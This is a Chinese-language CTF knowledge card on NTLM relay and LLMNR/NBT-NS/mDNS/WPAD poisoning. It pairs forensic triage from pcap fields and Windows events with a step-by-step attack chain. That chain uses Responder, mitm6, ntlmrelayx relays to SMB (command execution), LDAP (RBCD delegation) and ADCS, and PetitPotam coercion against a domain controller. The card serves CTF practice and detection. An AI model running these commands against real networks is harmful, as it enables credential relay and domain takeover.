---
title: "CTF Misc - NTLM 中继与认证投毒"
categories: ["misc"]
topics: ["NTLM 认证投毒", "LLMNR/NBT-NS 欺骗", "SMB 与 LDAP 中继", "强制认证触发", "签名与通道绑定约束"]
signals: ['抓包出现 LLMNR/NBT-NS/mDNS 查询后攻击机立即返回响应', '受害主机向攻击机发起 445/389 连接，但攻击机不提供对应服务', 'NTLMSSP Type3 AUTHENTICATE 的 domain/user/workstation 与目标服务不匹配', 'Security 4624 类型 3 的 Logon Process 为 NtLmSsp、源 IP 是攻击机', 'DC 上 4776 高频出现且源工作站名与真实客户端不符', 'LDAP 未强制签名，出现 2889 告警或未签名 SASL 绑定', 'EFSRPC/DFSNetPath 调用后紧跟受害机向攻击机的出站 SMB 连接', '4662 出现对 msDS-AllowedToActOnBehalfOfOtherIdentity 的写入']
load_when: "题目给出内网 pcap、NTLMSSP 报文、Responder 或 ntlmrelayx 痕迹、强制认证与中继链，需要判定投毒源、中继目标与签名约束时加载。"
---

# CTF Misc - NTLM 中继与认证投毒

> **适用版本**：Windows Server 2012 R2–2025、Windows 10/11；SMB/LDAP 签名默认策略、NTLM 审计与 EPA 行为随累积更新变化，具体以目标补丁级别实测为准
> **最后更新**：2026-12-14
> **覆盖**：NTLM 协商/挑战/认证三段报文、LLMNR/NBT-NS/mDNS 投毒、SMB 与 LDAP 中继的签名约束、强制认证触发、4624/4776/5145/2889 取证与 pcap 对齐
> **参考**：Microsoft NTLM 概述、Responder、Impacket、PetitPotam、mitm6
> **边界**：本文讲内网认证投毒与 NTLM 中继链；Kerberos 报文与 Web 侧 NTLM/Negotiate 的字段级细节见 `knowledge/web-kerberos-ntlm-web.md`，AD CS 的模板与 ESC8 证书侧配置见 `knowledge/misc-adcs-esc1-esc8.md`，本文不重复这两块

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

中继题的现场通常是「一段 pcap + 几条登录日志 + 一个没签名的服务」。先分清三件事：谁发起了认证（投毒还是强制）、认证被转到了哪里（SMB/LDAP/HTTP/RPC）、目标是否允许这种认证（签名、EPA、通道绑定）。

1. 抓包中先出现 LLMNR（UDP 5355）、NBT-NS（UDP 137）或 mDNS（UDP 5353）查询，随后同一地址立刻返回响应，响应里的 IP 指向攻击机而不是真实主机。
2. 受害机主动向攻击机发起 SMB（445/139）或 LDAP（389/636）连接，而这些服务本不该由该主机提供。
3. NTLMSSP 三段齐全：Type1 `NEGOTIATE` 的 flags 未置 `NTLMSSP_NEGOTIATE_SIGN`/`SEAL`，Type2 `CHALLENGE` 由攻击机发出，Type3 `AUTHENTICATE` 携带受害机凭据与 workstation 字段。
4. 安全日志 4624 类型 3（网络登录），`Logon Process` 为 `NtLmSsp`，`Authentication Package` 为 `NTLM`，源 IP/工作站是攻击机。
5. DC 上 4776（凭据验证）高频出现且 `Workstation` 字段与真实客户端名不符——说明认证被转到了 DC，而客户端并不知道自己连的是谁。
6. SMB 侧 5145 显示访问 `\IPC$`、`\NETLOGON`、`\SYSVOL`，`Relative Target Name` 与预期业务不符，通常出现在中继到 SMB 做后续利用时。
7. LDAP 侧出现 2889（检测到未签名的 SASL 绑定）或 4624 类型 3 伴随 4662 对 `msDS-AllowedToActOnBehalfOfOtherIdentity` 的写入，这是 RBCD 路线。
8. 受害机上出现 EFSRPC/DFSNetPath 相关 RPC 调用（`PetitPotam`/`DFSCoerce` 特征），紧接着一条向攻击机的出站 SMB 连接，这就是「强制认证」。
9. 攻击机侧进程/端口特征：`Responder` 监听 445/139/80/3128，`ntlmrelayx.py` 默认开 80/443 并等待连接；离线题给的 pcap 里能看到 SYN 后没有实际文件传输。
10. 4648（显式凭据登录）与 4624 类型 3 的时间差极短，且目标服务并不接受交互登录，说明认证是被「借用」而非用户主动登录。
11. 攻击机在 `ntlmrelayx` 的 `-of` 输出文件里留下 `DOMAIN/user::domain:challenge:response` 形态的 NetNTLMv2 串；离线题常直接给这个文件。
12. 受害机 DNS 缓存或 `ipconfig /displaydns` 里出现指向攻击机的可疑记录（尤其 WPAD 与短名），可反推投毒是否成功。

## 核心知识点

### NTLM 三段：谁在跟谁说话

NTLM 是挑战-应答协议，三段报文决定了中继的可行性：

- **Type1 NEGOTIATE**：客户端声明能力与安全标志。`NTLMSSP_NEGOTIATE_SIGN`/`SEAL` 若被协商，后续消息签名会把「目标服务」绑进签名，中继到另一服务就会校验失败。
- **Type2 CHALLENGE**：服务端给出 8 字节随机挑战与自己的 flags。攻击机作为中继时，这个挑战由真正的目标服务生成并原样转发，受害机签的是「给目标的应答」。
- **Type3 AUTHENTICATE**：含 domain、user、workstation 与两个 NTProofStr。中继成功的前提是目标接受这段应答，因此目标的签名/绑定策略比受害机的配置更关键。

中继的本质是「让受害机对目标认证」，所以攻击机不需要破解密码。凡是能诱导受害机发起 NTLM 认证的通道都可作为投毒面，凡是接受 NTLM 且不校验通道的服务都可作为中继目标。

- `NTLMSSP_NEGOTIATE_EXTENDED_SESSIONSECURITY`（ESS）存在时挑战里含时间戳与客户端 nonce，重放窗口极短，这也是「抓包重放」不可行的原因。
- `NTLMSSP_NEGOTIATE_OEM_DOMAIN_SUPPLIED`/`UNICODE` 影响用户名编码，跨语言环境的乱码是常见解析陷阱。
- Type3 里的 workstation 字段由客户端填写，不可作为身份强证据；真实身份看 `TargetUserName` 与后续 4624 的 `TargetUserSid`。
- 同一段 Type3 若被转发到多个目标，只有第一个成功，其余会因挑战不匹配失败，所以「并发中继」需要为每个目标建立独立连接。

### 投毒面：LLMNR、NBT-NS、mDNS 与 WPAD

投毒解决的是「受害机本来想找某台主机，但解析失败，于是广播询问」：

- LLMNR（5355）与 NBT-NS（137）在 DNS 解析失败时触发，局域网内任何主机都能应答，应答里填攻击机 IP 即可让受害机连过来。
- mDNS（5353）用于 `.local` 名字，同样可伪造响应；`mitm6` 则走 DHCPv6 + DNS，接管 IPv6 环境的解析。
- WPAD（3128）依赖代理自动发现，攻击者响应 `wpad` 查询后成为代理，受害机的 HTTP 认证会被转走。
- Responder 默认只应答并抓取挑战/应答（拿到 NetNTLMv2 hash 供离线破解），要中继必须关掉对应服务的应答（`-r`/关闭 SMB 与 HTTP）或改用 `ntlmrelayx` 的 `--no-smb-server` 思路分工。

判据：投毒的痕迹在 pcap 的 UDP 广播与伪造响应，中继的痕迹在 TCP 连接与后续认证日志。两者往往同题出现，但责任主体不同。

- LLMNR 与 NBT-NS 只在「DNS 解析失败」时触发，因此目标名字拼错、主机下线或跨网段是投毒的机会窗口。
- 现代 Windows 默认仍启用 LLMNR 与 NBT-NS；关闭它们的组策略（`Turn off multicast name resolution`）是常见加固项，题面若给了该策略，投毒路线基本被堵。
- mDNS 只解析 `.local`，但 `mitm6` 走 IPv6 的优势是「DHCPv6 无认证」，能在不依赖广播的情况下接管 DNS。
- 投毒成功与中继成功是两件事：Responder 抓到 hash 但目标服务已禁用 NTLM 时，只能离线破解，不能中继。

### 中继目标与约束：签名、EPA 与通道绑定

不是所有服务都能当中继终点：

- **SMB**：目标未强制签名（`RequireSecuritySignature=0`）才可中继；Windows 域内文件服务器常开签名，工作站默认不开。中继成功后可用 `--smb2support` 执行命令或写文件。
- **LDAP/LDAPS**：目标未强制 LDAP 签名、且未启用通道绑定（EPA/CBT）时可中继；成功后常见利用是 RBCD（写 `msDS-AllowedToActOnBehalfOfOtherIdentity`）或影子凭据。
- **HTTP（ADCS Web Enrollment）**：`/certsrv` 接受 NTLM 且未开 EPA 时可中继申请证书，详见 ADCS 卡片。
- **RPC（ICertRequestD/ICPR）**：属于 ESC11 一类，绕过 HTTP 侧的限制，约束在 RPC 接口是否要求 `Packet Privacy`。
- **MSSQL**：`xp_dirtree`/`xp_fileexist` 可被用作强制认证触发器，同时 MSSQL 自身若允许 NTLM 登录也可作为中继终点。

同时要区分三件事：**签名**（消息完整性）、**EPA/CBT**（把 TLS 通道绑进认证）、**NTLM 是否被禁用**。任一环节收紧，中继路线就要换。

- SMB 签名分「enabled」与「required」两种状态，只有 required 才真正阻断中继；`smb2-security-mode` 与 `Get-SmbServerConfiguration` 的 `RequireSecuritySignature` 都以 required 为准。
- LDAP 的「签名」与「通道绑定」是两套机制：前者用 `LdapEnforceChannelBinding`/签名策略，后者校验 TLS 通道，缺一不可地看两项配置。
- 中继到 LDAP 时若目标是 `LDAPS`，需要目标证书被攻击机信任并完成 TLS，未加 `--tls` 时连到 636 会直接握手失败。
- 中继到 MSSQL 的认证是否可用取决于实例的登录模式与 `Extended Protection` 配置，不能只看端口开放。

### 强制认证：不靠投毒也能让机器来认证

强制认证（coerce）利用的是「服务端主动向攻击者指定的 UNC 路径发起认证」：

- `PetitPotam` 走 `EFSRPC` 的 `EfsRpcOpenFileRaw`/`EfsRpcEncryptFileSrv`，让受害机以机器账户向指定路径认证。
- `DFSCoerce` 走 `MS-DFSNM` 的 `NetDfsRemove`/`NetDfsAddStdRoot` 一类调用。
- 打印机漏洞（`PrinterBug`/`SpoolSample`）走 `MS-RPRN` 的 `RpcRemoteFindFirstPrinterChangeNotificationEx`。
- 触发只需要目标可达且有相应 RPC 接口权限（通常域内任意用户即可），不要求攻陷受害机。

补丁状态决定可行性：微软在 2021–2022 年分批对 EFSRPC 等接口加限制，之后又出现绕过变体。题目若给了补丁级别，先查该接口是否仍允许匿名/低权限触发，不要默认「PetitPotam 一定可用」。

- 强制认证的成功判据是「受害机向攻击机发起出站认证」，不是「调用返回成功」；`PetitPotam` 打印 `EfsRpcOpenFileRaw` 成功但攻击机没收到连接，说明触发路径上的解析被拦。
- 触发通常需要一次有效的域内认证（低权限用户即可），完全匿名在多数补丁级别下已被拒。
- 触发点与中继点可以不同机：先让受害机连 A 机，再把 A 机的认证转给 B 服务；pcap 里会看到两段连接。
- 打印机路径对 Spooler 服务状态敏感，`Spooler` 停止时 `PrinterBug` 直接失败，先 `sc query spooler` 确认。

### 时效性：当前版本窗口与失效分层

| 状态 | 判定依据 | 2023–2026 锚点 |
| --- | --- | --- |
| 仍然成立 | 目标未强制 SMB/LDAP 签名，且允许 NTLM | 大量内网仍保留默认「未签名」；2023–2025 的域渗透题仍以未签名服务为入口 |
| 条件可用 | 签名已开但 EPA/CBT 未开；或改投 HTTP/RPC | 2023 起新装环境更常开签名，但通道绑定需额外配置，HTTP 侧仍是常见缺口 |
| 窗口收窄 | LDAP 签名强制、NTLM 审计转阻断、强制认证接口被补丁限制 | 2024 年起 LDAP 签名与 NTLM 弃用路线分批推进，以 Windows 累积更新说明为准 |
| 已失效 | 目标只允许 Kerberos、开启 EPA 与签名，NTLM 被策略禁用 | 此时中继报文在目标侧被拒，事件里只剩 4625 或协商失败 |
| 仅历史题 | 依赖已修补的 `PetitPotam`/`PrinterBug` 变体或已下线的服务 | 2021–2022 的强制认证漏洞多已修补，老补丁级别镜像仍可按历史路径复现 |
| 局部可用 | 目标拒绝 NTLM 但允许 Kerberos 的 Web 服务可被「认证降级」探测 | 2023 年后 IIS 侧 `Negotiate` 仍可能回落到 NTLM，需看 `WWW-Authenticate` 顺序 |
| 仅捕获不可中继 | Responder 抓到 NetNTLMv2 但目标禁用 NTLM | 只能离线破解或改投其他服务，事件侧无 4624 类型 3 |

判断顺序：先看目标是否接受 NTLM（协商失败就结束），再看签名，再看 EPA/CBT，最后才谈利用。不要从「有 Responder 流量」直接推到「中继成功」。

- 2026 年若题面给的是 Windows 11 25H2 镜像，默认仍允许 NTLM 出站；变的是审计与签名默认值，按 `LmCompatibilityLevel` 与补丁说明实测。

### 取证：pcap 字段与 Windows 事件的对齐

- **pcap 侧**：`ntlmssp.auth.username`、`ntlmssp.auth.domainname`、`ntlmssp.auth.hostname`、`ntlmssp.negotiateflags` 四个字段足够还原「谁对谁认证」；`smb2.filename` 能看出中继后访问了哪个共享。
- **事件侧**：4624 类型 3 给登录时间与源 IP，4776 给凭据验证与工作站名，5145 给共享访问，2889 给未签名 LDAP 绑定，4662 给目录写入。
- **对齐方法**：以 Type3 的时间戳为锚，向前找 LLMNR/NBT-NS 响应或 RPC 调用，向后找目标侧的事件；三个时间点落在同一秒级窗口内才算一条完整链。
- **反证**：如果 pcap 里 Type2 challenge 在不同目标间完全相同，说明是重放或复用，而不是真正的中继；如果只有 4624 没有 4776，说明是本地账户或缓存凭据。

离线题常故意删掉一半日志。缺 4776 时用 5145 的源 IP 补，缺 4624 时用 pcap 的 Type3 补，但要在结论里注明「事件缺失，依据 pcap」。

- 4776 的 `Workstation` 是「谁在验证」，4624 的 `WorkstationName` 是「谁在登录」，两者不一致往往是中继的强信号。
- 5145 的 `IpAddress` 与 `Relative Target Name` 能补出中继后访问了哪些共享，即使 4624 被清也能定位。
- 若 pcap 只含 TLS 流量，先解密或看 `Client Hello` 的 SNI 与证书，NTLM over TLS 的报文不可见时只能靠事件侧。
- 事件时区与 pcap 时区（UTC）不一致是常见错判来源，先统一到 UTC 再对齐。
- `4624` 类型 3 的 `AuthenticationPackage` 为 `NTLM` 时才计入；Kerberos 登录同为类型 3，别混算。
- 中继到 LDAP 成功会在目标 DC 上产生 4624 类型 3 与 5136（RBCD 写入），两者时间差通常小于 1 秒。
- 只看到 4624 没有 5145 时，中继可能只完成认证而没有访问共享；把「认证成功」与「成功落地」分成两条结论写。

## 攻击链与解题流程

### Step 1：只读判定投毒源与中继目标

**目的**：先确认「认证从哪来、被转到哪去」，再决定用投毒还是强制认证。

**命令**：

```powershell
tshark -r capture.pcap -Y "ntlmssp" -T fields -e frame.time -e ip.src -e ip.dst -e ntlmssp.auth.username -e ntlmssp.auth.domainname -e ntlmssp.auth.hostname
tshark -r capture.pcap -Y "llmnr || nbns || mdns" -T fields -e frame.time -e ip.src -e ip.dst -e dns.qry.name
tshark -r capture.pcap -Y "ntlmssp.ntlmserverchallenge" -T fields -e frame.time -e ip.src -e ntlmssp.ntlmserverchallenge
Get-WinEvent -LogName Security -MaxEvents 500 | Where-Object { $_.Id -in 4624,4776,5145,2889 } | Select-Object TimeCreated, Id, Message
```

**失败分支**：`tshark` 报 `The file "capture.pcap" doesn't exist` 或 `permission denied`，先确认路径与文件权限；`-Y "ntlmssp"` 无输出说明抓包点不在认证路径上（常见于只抓了交换机上联口），改用 `-Y "tcp.port==445 || tcp.port==389"` 再看；`Get-WinEvent` 报 `No events were found` 是审核策略未开或日志被清，改用 pcap 结论并注明。

### Step 2：起投毒与中继，确认 Type3 到达

**目的**：验证受害机的认证确实能被引到攻击机，并且能被转发到目标服务。

**命令**：

```bash
responder -I eth0 -wrv -F
ss -lntup | grep -E ':(445|139|389)'
ntlmrelayx.py -tf targets.txt -smb2support -of hashes.txt
mitm6 -d corp.local -i eth0
```

**失败分支**：`responder` 报 `Address already in use` 说明 445/139 被占（Samba 或另一个 Responder 实例），先 `ss -lntup` 查占用；`ntlmrelayx` 一直等不到连接，通常是 Responder 同时在应答 SMB 导致认证没被转发，需关闭 Responder 的 SMB/HTTP 应答或分两台机；`mitm6` 报 `No DHCPv6 server` 说明环境不支持 IPv6，改回 LLMNR/NBT-NS 投毒。

### Step 3：中继到 SMB 并验证约束

**目的**：确认目标的 SMB 签名状态，判断能否直接执行命令或写文件。

**命令**：

```bash
nmap --script smb2-security-mode.nse -p 445 10.0.0.20
nmap --script ldap-rootdse -p 389 10.0.0.10
ntlmrelayx.py -t smb://10.0.0.20 -smb2support -c "whoami"
crackmapexec smb 10.0.0.20 --gen-relay-list relay.txt
```

**失败分支**：`Signing is required, aborting` 表示目标强制 SMB 签名，中继被拒；`STATUS_ACCESS_DENIED` 表示中继成功但账户无权限（常见于中继到非管理共享）；`STATUS_LOGON_FAILURE` 说明目标侧 NTLM 被策略禁用或凭据不被接受；`smb2-security-mode` 显示 `message signing enabled and required` 时不要浪费时间重试同一目标。

### Step 4：中继到 LDAP 做 RBCD

**目的**：验证 LDAP 是否接受未签名绑定，并把机器账户权限写到目标对象上。

**命令**：

```bash
ntlmrelayx.py -t ldap://10.0.0.10 --delegate-access --escalate-user 'machine$'
ldapsearch -x -H ldap://10.0.0.10 -s base -b "" supportedCapabilities dnsHostName
ldapsearch -x -H ldap://10.0.0.10 -D 'user@corp.local' -w 'pass' -b "DC=corp,DC=local" "(msDS-AllowedToActOnBehalfOfOtherIdentity=*)"
bloodyAD -u user -p 'pass' -d corp.local --host 10.0.0.10 get object 'DC01$' --attr msDS-AllowedToActOnBehalfOfOtherIdentity
```

**失败分支**：`strongerAuthRequired`（LDAP 错误 8）表示目标强制签名，需换中继目标；`unwilling to perform`（53）常见于通道绑定或 ACL 拒绝；`invalidCredentials`（49）说明中继的账户不被 LDAP 接受；`--delegate-access` 成功但没有输出时，检查中继的账户是否为机器账户，用户账户走 RBCD 需要额外的可写权限。

### Step 5：中继到 ADCS 或走强制认证，并与日志对账

**目的**：在 SMB/LDAP 都收紧时改投 HTTP 或强制认证，并把整条链在事件里闭合。

**命令**：

```bash
ntlmrelayx.py -t http://ca01.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template Machine
python3 PetitPotam.py -d corp.local -u user -p 'pass' 10.0.0.50 dc01.corp.local
sc query spooler
tshark -r capture.pcap -Y "ntlmssp.auth.username" -T fields -e frame.time -e ip.src -e ip.dst
Get-WinEvent -LogName Security -MaxEvents 300 | Where-Object { $_.Id -in 4624,4662,4768 } | Select-Object TimeCreated, Id
```

**失败分支**：`RPC_S_ACCESS_DENIED`/`RPC_S_CALL_FAILED` 说明强制认证接口被补丁限制或权限不足，换 `DFSCoerce` 或打印机路径；`401 Unauthorized` 且只给 `Negotiate` 说明 CA 端点不接受 NTLM 或已开 EPA；`--adcs` 无输出说明模板 ACL 不允许中继得到的账户注册；事件侧只有 4624 没有 4662，说明 RBCD 写入被 ACL 拒，需回 Step 4。

## 常见变体与绕过

1. **LLMNR 投毒**：受害机解析失败后广播，攻击机应答。检测差异是 5355 广播与伪造应答，中继链通常在数秒内完成。
2. **NBT-NS 投毒**：老式 NetBIOS 名字解析，137 端口响应。检测差异是 UDP 137 的响应来自非 WINS 服务器。
3. **mDNS 投毒**：`.local` 名字被伪造。检测差异是 5353 多播响应与真实主机冲突。
4. **WPAD 代理投毒**：响应 `wpad` 查询并接管代理。检测差异是受害机 HTTP 请求经攻击机 3128 转发，认证头出现在代理日志里。
5. **SMB→SMB 中继**：投毒后中继到未签名文件服务器。检测差异是 5145 的共享访问与 4624 类型 3 同源。
6. **SMB→LDAP RBCD**：中继到 DC 写 `msDS-AllowedToActOnBehalfOfOtherIdentity`。检测差异是 4662 的写入对象与 2889 告警。
7. **SMB→HTTP ADCS（ESC8）**：中继到 `/certsrv` 取证书。检测差异是 IIS 日志的 `POST /certsrv/certfnsh.asp` 与 CA 侧 4886。
8. **SMB→RPC（ESC11）**：绕过 HTTP 限制直接打 CA 的 RPC 接口。检测差异是 RPC 端点调用与 CA 服务侧日志，没有 HTTP 请求。
9. **强制认证组合**：`PetitPotam` + `DFSCoerce` + `PrinterBug` 轮换。检测差异是受害机的 RPC 调用类型不同，出站 SMB 连接的触发者不同。
10. **中继到 MSSQL**：中继认证到 SQL Server 并以 `sysadmin` 执行。检测差异是 SQL 登录日志与 `xp_cmdshell` 相关事件。
11. **NTLM 版本降级**：诱导目标提交 NTLMv1 应答，再离线破解或中继。检测差异是 `LmCompatibilityLevel` 与 pcap 里 Type3 的应答长度（NTLMv1 为 24 字节）。
12. **中继到 Exchange/WSUS 一类应用**：认证被应用层直接映射为高权限（历史链 PrivExchange 即此类）。检测差异是应用日志里的 NTLM 登录与后续管理操作，主机侧没有 4624 类型 3。

## 工具与脚本模板

1. `Responder`：LLMNR/NBT-NS/mDNS/WPAD 投毒与 hash 捕获，`-wrv` 开启 WPAD/应答/verbose。
2. `impacket ntlmrelayx.py`：中继核心，`-t` 指目标、`--smb2support` 兼容 SMB2、`--adcs` 走证书。
3. `mitm6`：DHCPv6 + DNS 接管，适合 IPv6 环境下的投毒。
4. `PetitPotam` / `DFSCoerce` / `Coercer`：强制认证触发，`Coercer` 支持多接口轮询。
5. `Wireshark` / `tshark`：`ntlmssp` 过滤与字段提取，是离线题的主要证据源。
6. `tcpdump`：无 GUI 环境抓包，配合 `-w` 落盘再分析。
7. `nmap` `smb2-security-mode` / `ldap-rootdse`：只读判定签名与端点能力。
8. `CrackMapExec` / `NetExec`：`--gen-relay-list` 批量筛出未签名目标。
9. `bloodyAD` / `ldapsearch`：读 RBCD 属性、验证写入结果。
10. `enum4linux-ng`：只读枚举共享、会话与签名配置。
11. `pcredz` / `PCredz`：从 pcap 里提取凭据类字符串，适合快速定位。
12. `impacket secretsdump`：中继到 SMB 后若拿到本地管理员凭据，用其读取 SAM/LSA（属另一条链，注意与本文边界区分）。
13. `smbclient`/`smbmap`：只读验证签名协商结果与共享可见性，`-m SMB3` 可确认 SMB2/3 行为差异。
14. `Impacket` 的 `smbserver.py`：搭建受控接收端，用于在实验环境复现「强制认证回到攻击机」的最小闭环。

```powershell
# audit-ntlm-logon.ps1 —— 只读：按源工作站聚合 NTLM 网络登录，标出疑似中继
$events = Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624; StartTime=(Get-Date).AddDays(-1)} -ErrorAction SilentlyContinue
$rows = foreach ($e in $events) {
  $x = [xml]$e.ToXml()
  $d = @{}
  foreach ($n in $x.Event.EventData.Data) { $d[$n.Name] = $n.'#text' }
  if ($d['LogonType'] -eq '3' -and $d['AuthenticationPackageName'] -match 'NTLM') {
    [pscustomobject]@{
      Time        = $e.TimeCreated
      User        = $d['TargetUserName']
      Domain      = $d['TargetDomainName']
      Workstation = $d['WorkstationName']
      SourceIp    = $d['IpAddress']
      Process     = $d['ProcessName']
    }
  }
}
$rows | Group-Object SourceIp, Workstation |
  Sort-Object Count -Descending |
  Select-Object Count, Name, @{n='Users';e={($_.Group.User | Sort-Object -Unique) -join ','}}
```

- 脚本只读，输出按「源 IP + 工作站」聚合的 NTLM 网络登录；同一源 IP 对应多个不相关账户、且 `Process` 为空时，优先怀疑中继而非正常业务。

## 易错点与验证

| 现象 | 原因 | 验证方式 |
| --- | --- | --- |
| 中继报 `Signing is required` | 目标强制 SMB 签名 | `nmap --script smb2-security-mode` 看 required 标志，换目标 |
| LDAP 报 `strongerAuthRequired` | 目标强制 LDAP 签名 | 查域策略与 2889 事件，改投 HTTP/RPC |
| `ntlmrelayx` 收不到连接 | Responder 与中继争用 445/139 | `ss -lntup` 查端口，关闭 Responder 的 SMB 应答 |
| 中继成功但命令不执行 | 中继账户权限不足或目标拒绝远程执行 | 看目标 4624 与 5145，确认账户是否管理员 |
| pcap 有 Type3 但事件里没有 4624 | 审核策略关闭或日志被清 | 用 4776/5145 交叉验证，结论注明依据 pcap |
| 同一 challenge 出现在多个目标 | 重放或工具复用挑战 | 对比 `ntlmssp.negotiateflags` 与时间戳 |
| 拿到 NetNTLMv2 hash 却无法中继 | 只完成了捕获，没有转发；或目标需要 Kerberos | 检查 Responder 是否关闭了对应服务应答，确认目标认证方式 |
| 强制认证报 `RPC_S_ACCESS_DENIED` | 接口被补丁限制或权限不足 | 换 `DFSCoerce`/打印机接口，先确认补丁级别 |
| 中继到 636 端口握手失败 | LDAPS 需要先建 TLS，且攻击机不信任目标证书 | 加 `--tls` 并核验证书链，或改投 389 |
| 中继到的账户是机器账户却只有普通权限 | 机器账户的默认权限有限，RBCD 需要目标对象的写权限 | 检查目标对象 ACL 与中继账户的 `msDS-AllowedToActOnBehalfOfOtherIdentity` 写入结果 |

## 进阶方向

- 梳理 NTLM 弃用与审计路线（2023–2026 的分阶段策略），把「审计模式」与「阻断模式」下的事件差异做成判定表。
- 研究 EPA/CBT 与 TLS 中继的组合边界，判断通道绑定开启后哪些协议仍有缺口。
- 系统化比较 `PetitPotam`、`DFSCoerce`、`PrinterBug` 在各补丁级别的可用性，形成强制认证的触发矩阵。
- 把 pcap 的 `ntlmssp` 字段与 Windows 事件做自动化关联，产出「一条链一张表」的取证模板。
- 研究 MSSQL/Exchange/WSUS 等应用层中继终点的历史链（如 PrivExchange），理解「应用接受 NTLM」如何放大影响。
- 用 ETW（`Microsoft-Windows-NTLM` 与 Netlogon）补足安全日志缺失时的投毒检测。
- 把「未签名目标清单」的枚举做成只读脚本，输出 SMB/LDAP/HTTP 三类端点的签名与 EPA 状态，作为入场即得的判定依据。

## 参考来源

- [NTLM Overview（Microsoft Learn）](https://learn.microsoft.com/en-us/windows-server/security/kerberos/ntlm-overview)（访问于 2026-12-14）
- [T1557.001 Name Resolution Poisoning and SMB Relay（MITRE ATT&CK）](https://attack.mitre.org/techniques/T1557/001/)（访问于 2026-12-14）
- [T1187 Forced Authentication（MITRE ATT&CK）](https://attack.mitre.org/techniques/T1187/)（访问于 2026-12-14）
- [Responder（lgandx）](https://github.com/lgandx/Responder)（访问于 2026-12-14）
- [Impacket（fortra）](https://github.com/fortra/impacket)（访问于 2026-12-14）
- [PetitPotam（topotam）](https://github.com/topotam/PetitPotam)（访问于 2026-12-14）
- [DFSCoerce（Wh04m1001）](https://github.com/Wh04m1001/DFSCoerce)（访问于 2026-12-14）
- [mitm6（dirkjanm）](https://github.com/dirkjanm/mitm6)（访问于 2026-12-14）
- [NTLMSSP 显示过滤器字段（Wireshark）](https://www.wireshark.org/docs/dfref/n/ntlmssp.html)（访问于 2026-12-14）
